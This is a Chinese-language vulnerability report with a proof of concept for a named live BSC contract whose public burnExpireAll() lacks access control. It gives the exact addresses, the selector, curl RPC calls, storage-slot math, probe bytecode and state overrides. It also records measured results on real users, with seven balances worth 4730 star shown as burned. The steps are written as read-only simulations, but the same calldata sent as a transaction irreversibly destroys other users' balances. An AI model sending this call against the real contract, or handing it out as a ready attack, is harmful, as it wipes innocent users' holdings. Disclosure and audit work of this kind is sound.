# BSC star 合约 burnExpireAll() 零鉴权批量销毁 star 余额

## 0. 结论（一句话）
`burnExpireAll()` 是 public 且无任何访问控制（无 onlyOwner / onlyRole / onlyEOA）的**破坏性**函数：
任意未绑定 EOA 调一次，契约就会把「过期窗口」内所有 `unstakeTime` 距今 >180 天且 `balances>0` 的用户的
**全部 star 账本余额清零**（不可逆，无退款路径）。调用者零收益、无任何 MSC/代币转账。

- 目标合约（BSC 主网）：`0xe5832746125FF2775e8f2443044909eA349389CD`
- 实现合约：`0x0360f3bd19836e6ea06be006007546034d242801`
- selector：`burnExpireAll()` = `0xd151b8a9`（源码 keccak 与实现合约 dispatch 表 offset 2343 互证）
- MSC：`0x216cB9042b03D6Ee1345b1f1E2Bef7772660d767`；Oracle：`0xdEAfCB445eFF943cDbd2e615F73b26Bb3C65293c`

## 1. 前置条件
- 任意 BSC 公共 RPC，能发 `eth_call`；要看状态差分需支持 `debug_traceCall`（publicnode 常可用，drpc 公共档常限流，可互换重试）。
- 无需账号、资金、私钥或已绑定身份；`from` 用任意未绑定 EOA（示例 `0x33c719f918a8ab16c6a8d26bb20769486b29ea3c`）。
- 目标用户满足：`unstakeTime[user] != 0`、`balances[user] > 0`、`block.timestamp - unstakeTime[user] > 15552000`（180 天）。
- `IMSCOracle(oracle).mscPrice() > 0`，否则整个函数 revert `Staking: MSC price is zero`。
- 全程只读：`eth_call` / `debug_traceCall` / `eth_getStorageAt` / `stateDiff` override，不需要广播交易。

## 2. 源码依据（MorningStar.sol）
```solidity
uint256 public constant MAX_UNSTAKE_TIME = 180 days;  // 15552000
uint256 public constant MAX_CIRCLE = 50;

function burnExpireAll() public {                     // ← 无任何 modifier
    uint256 totalUsers = joinedAddress.length;
    if (totalUsers == 0) { emit BatchExpireBurn(0, expireIndex, block.timestamp); return; }
    uint256 price = IMSCOracle(oracle).mscPrice();
    require(price > 0, "Staking: MSC price is zero");
    uint256 i = 0;
    while (i < MAX_CIRCLE) {
        address currentUser = joinedAddress[expireIndex % totalUsers];
        burnExpire(currentUser, price);
        expireIndex = (expireIndex + 1) % totalUsers;
        i++;
        if (expireIndex == 0) break;                  // 走满一圈提前结束
    }
    emit BatchExpireBurn(processedCount, expireIndex, block.timestamp);
}

function burnExpire(address currentUser, uint256 price) internal {
    if (currentUser == address(0)) return;
    if (unstakeTime[currentUser] == 0) return;
    if (balances[currentUser] == 0) return;
    if (block.timestamp - unstakeTime[currentUser] > MAX_UNSTAKE_TIME) {   // ← 唯一门
        burn(currentUser, balances[currentUser], price, 4);
    }
}

function burn(address sender, uint256 _star, uint256 _price, uint256 starType) internal {
    // 沿推荐链 <=D_MAX(30) 逐级 teamTotalInvestValue[parent] -= _star
    totalSupply -= _star;
    balances[sender] -= _star;
    teamTotalInvestValue[sender] -= _star;
    releaseStars[sender] += _star;            // 「已释放」计数，但没有真的发币
    nonce++;
    starRecords[sender].push(StarRecord({id: nonce, star: _star, timestamp: block.timestamp,
                                        starType: starType /*=4*/, sign: 0}));
    if (balances[sender] == 0) delete unstakeTime[sender];
    emit Transfer(sender, address(0), _star);
    emit UnStaked(sender, _star, _price, block.timestamp);
}
```
要点：
1. 门变量是 `unstakeTime`，不是 `lastStakeTimes`（后者旧不触发）。
2. `burn()` 内**没有**任何 `msc/ierc20.transfer` 或 mint —— 只改账本，所以不是直接取财。
3. `burnExpireAll` 被 `unstake()` / `addStar()` 内部调用，因此这不是死代码，链上真实会执行。

## 3. 复现步骤（只读）

### Step 1｜一条请求定性：有没有调用者授权门
```bash
curl -sS --noproxy '*' -X POST https://bsc-rpc.publicnode.com \
  -H 'Content-Type: application/json' -d '{
  "jsonrpc":"2.0","id":1,"method":"eth_call","params":[{
    "from":"0x33c719f918a8ab16c6a8d26bb20769486b29ea3c",
    "to":"0xe5832746125FF2775e8f2443044909eA349389CD",
    "data":"0xd151b8a9"
  },"latest"]}'
```
判据：`{"result":"0x"}` 且无 `error` → 无 revert，调用被完整执行（存在授权门时这里必然是 revert）。

### Step 2｜同调用看状态差分（证明真的烧了别人的余额）
```bash
curl -sS --noproxy '*' -X POST https://bsc.drpc.org \
  -H 'Content-Type: application/json' -d '{
  "jsonrpc":"2.0","id":2,"method":"debug_traceCall","params":[{
    "from":"0x33c719f918a8ab16c6a8d26bb20769486b29ea3c",
    "to":"0xe5832746125FF2775e8f2443044909eA349389CD",
    "data":"0xd151b8a9"
  },"latest",{"tracer":"prestateTracer","tracerConfig":{"diffMode":true}}]}'
```
看三处：
- `post[STAR].storage` 中 `nonce` +N、`expireIndex` 前移 50（或绕回）、`totalSupply` 下降；
- `nonce` 增量 N == 本次新产生的 `starType=4` StarRecord 条数 == 本次受害用户数；
- `post` 的账户集合**只有** `[from, STAR]` → 没有任何 MSC/代币账户被触及，调用者零收益。

### Step 3｜列出窗口内确切受害者与金额
`joinedAddress` 是动态数组，slot 165；元素 i 的 slot = `keccak256(pad(165)) + i`。
`balances` / `unstakeTime` 是 mapping，slot 152 / 156；`mapping[addr]` 的 slot = `keccak256(pad(addr)+pad(slot))`。
对 `joinedAddress[expireIndex .. expireIndex+49]` 逐个读 `balances(user)`（selector `0x27e235e3`）与 `unstakeTime(user)`（selector `0x950a6d35`），
筛出 `balances>0 && unstakeTime!=0 && now-unstakeTime>180d` 的地址，金额合计应与 Step 2 的记录集合逐笔吻合。

> 实测：expireIndex=1200，窗口 50 人中恰 7 人过期（181.49~286.59 天）且余额非零：
> 3454.1353 / 386.8214 / 59.2578 / 42.5891 / 154.3936 / 297.7707 / 335.2470 star，合计 **4730.215045344071 star**。

### Step 4｜单次调用内直接看到「他人余额被清零」+ 阳性/阴性对照
部署一个 helper 合约（或用 stateOverride 给任意地址塞代码）在同一笔 `eth_call` 里先调 `STAR.burnExpireAll()`，再调 `STAR.balances(A)` 并返回：
```
63d151b8a9 60e0 1b 6000 52                      # mem[0:4] = burnExpireAll selector 0xd151b8a9
6000 6000 6004 6000 6000 73<STAR> 5a f1 50       # CALL STAR.burnExpireAll()
6327e235e3 60e0 1b 6000 52                       # mem[0:4] = balances(address) selector 0x27e235e3=keccak('balances(address)')
73<A> 6004 52                                     # mem[4:36] = A
6020 6020 6024 6000 6000 73<STAR> 5a f1 50       # CALL STAR.balances(A) -> mem[0x20]
6020 6020 f3                                     # RETURN mem[0x20:0x40]
```
然后把 `expireIndex` 指向 A 所在下标，用 `stateDiff` 改 `unstakeTime[A]`：
```json
{"jsonrpc":"2.0","id":4,"method":"eth_call","params":[
 {"from":"0x33c719f918a8ab16c6a8d26bb20769486b29ea3c",
  "to":"0x000000000000000000000000000000000000bEEF","data":"0x"},
 "latest",
 {"0x000000000000000000000000000000000000bEEF":{"code":"0x<probe>"},
  "0xe5832746125FF2775e8f2443044909eA349389CD":{"stateDiff":{
      "<expireIndex slot>":"0x…<A 的下标>",
      "<unstakeTime[A] slot>":"0x…<now-181d>"}}}]}
```
判据（实测数据）：
| 场景 | balances(A) 返回 | 结论 |
|---|---|---|
| 真实状态（无 override） | `0x…1970acc0efcd6ba71fa6` = 120137.6456210322 star | 基线 |
| `unstakeTime[A]=now-181d` | `0x00…00` = 0 | 他人余额被清零（阳性） |
| `unstakeTime[A]=now-1d` | 120137.6456210322 star 不变 | 阴性对照 |
| `lastStakeTimes[A]=now-181d`、`unstakeTime` 新 | 不变 | 证明门是 unstakeTime |

## 4. 影响与边界（如实）
- **不可逆**：`burn()` 只减 `balances`、增 `releaseStars`，**没有任何退款/还原入口**，也没有给受害者发 MSC；`delete unstakeTime` 后连「过期」线索都没了。
- **零收益**：`post` 账户集合无 MSC/代币账户，调用者拿不到任何资产 —— 属账本完整性破坏 / 定向 DoS（把对手或任意用户的可赎回 star 凭空抹掉），不是直接取财。
- 单次最多处理 `MAX_CIRCLE=50` 个窗口用户，`expireIndex` 每调一次前进 50；反复调用可轮询全表（每 1696 人约 34 次调用覆盖一圈）。
- 真实状态一次调用即烧掉 7 个真实用户合计 4730.215 star（单户最大 3454.1353 star，闲置 181~287 天）—— 说明危害现实存在，不是理论构造。

## 5. 失败时的常见原因
1. **revert `Staking: MSC price is zero`**：`oracle.mscPrice()` 返回 0（预言机异常/暂停），此时 burnExpireAll 整体回滚。
2. **`result=0x` 但无任何变化**：`joinedAddress` 为空，或窗口 50 人里没有过期且余额非零的用户；先跑 Step 3 批扫确认，再多调几次让 `expireIndex` 前移。
3. **`debug_traceCall` 报 method not found / 限流**：publicnode 与 drpc 互换；drpc 公共档对 debug 有速率限制，退避重试即可。
4. **`state` override 把存储清空**：必须用 `stateDiff`（增量覆盖），`state` 是整槽替换，会把其它存储归零导致探针结果全 0 的假阳性。
5. **storage slot 对不上**：实现合约升级后布局可能变，重新用 `keccak(pad(slot))` 推导，并用已知 getter（如 `totalSupply()`、`joinedAddress(0)`）校验 slot 正确性。
6. **用合约地址当 from 就断言"只有 EOA 能打"**：`burnExpireAll` 本身没有 `onlyEOA`，任何地址（含合约）都能调用；`eth_call` 也不需要私钥。

## 6. 原始取证（可复核）
- `phase2b_burn_20261111_001453.json`：S0 真实状态 trace（nonce+7、expireIndex 1200→1250、7 条 starType=4、post 仅 caller+STAR）；S1/S2/S3 对照；S4 from=A 同样成功。
- `phase3_probe_20261111_001621.json`：helper 单调用探针 P0~P3（含 `probe_code` 字节码、array slot 校验）。
- `phase4_window_20261111_001838.json`：joinedAddress[1200..1249] 批扫 + 7 人名单与金额，与 S0 记录集合 match=True。
